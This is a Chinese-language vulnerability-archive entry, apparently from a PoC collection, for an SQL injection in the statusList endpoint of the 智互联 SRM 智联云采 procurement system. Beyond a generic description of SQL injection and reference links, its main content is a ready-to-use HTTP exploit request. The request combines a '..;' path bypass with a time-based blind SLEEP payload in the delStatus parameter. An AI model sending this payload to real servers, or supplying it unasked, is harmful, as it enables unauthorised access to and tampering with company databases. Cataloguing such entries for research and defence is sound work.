---
title: 智互联SRM智联云采系统 statusList SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智互联SRM智联云采系统
published: '2024-11-20'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b7a35dad-0411-4134-bd9a-964f5f0b2952
biupoc_url: https://poc.biu.life/ti/_VTeeR0mouxow3EBYOyUxYTU3jyfi3TkCuxgsw68EMQbfV5285YukEoAF01z2j38q_g9dcVObBdSewxHfGVPX8xRA28AstLCly9ACt-WG80W86BV
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FstatusList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1859196222999150593
- https://www.ddpoc.com/DVB-2024-8481.html
- https://cn-sec.com/archives/3414630.html
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/3327726.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# 智互联SRM智联云采系统 statusList SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_VTeeR0mouxow3EBYOyUxYTU3jyfi3TkCuxgsw68EMQbfV5285YukEoAF01z2j38q_g9dcVObBdSewxHfGVPX8xRA28AstLCly9ACt-WG80W86BV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智互联SRM智联云采系统
- **收录日期**：2024-11-20
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /adpweb/static/..;/a/sys/sysMessage/statusList?companyName=1&officeName=1&orderBy=1&receiverName=1&sourceMessageId=1&delStatus=1%20AND%20(SELECT%207104%20FROM%20(SELECT(SLEEP(3)))xZoa) HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_智互联srm智联云采系统-statuslist-sql注入漏洞.http`](../../pocs/2024/2024_智互联srm智联云采系统-statuslist-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b7a35dad-0411-4134-bd9a-964f5f0b2952
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FstatusList%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1859196222999150593
- https://www.ddpoc.com/DVB-2024-8481.html
- https://cn-sec.com/archives/3414630.html
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/3327726.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
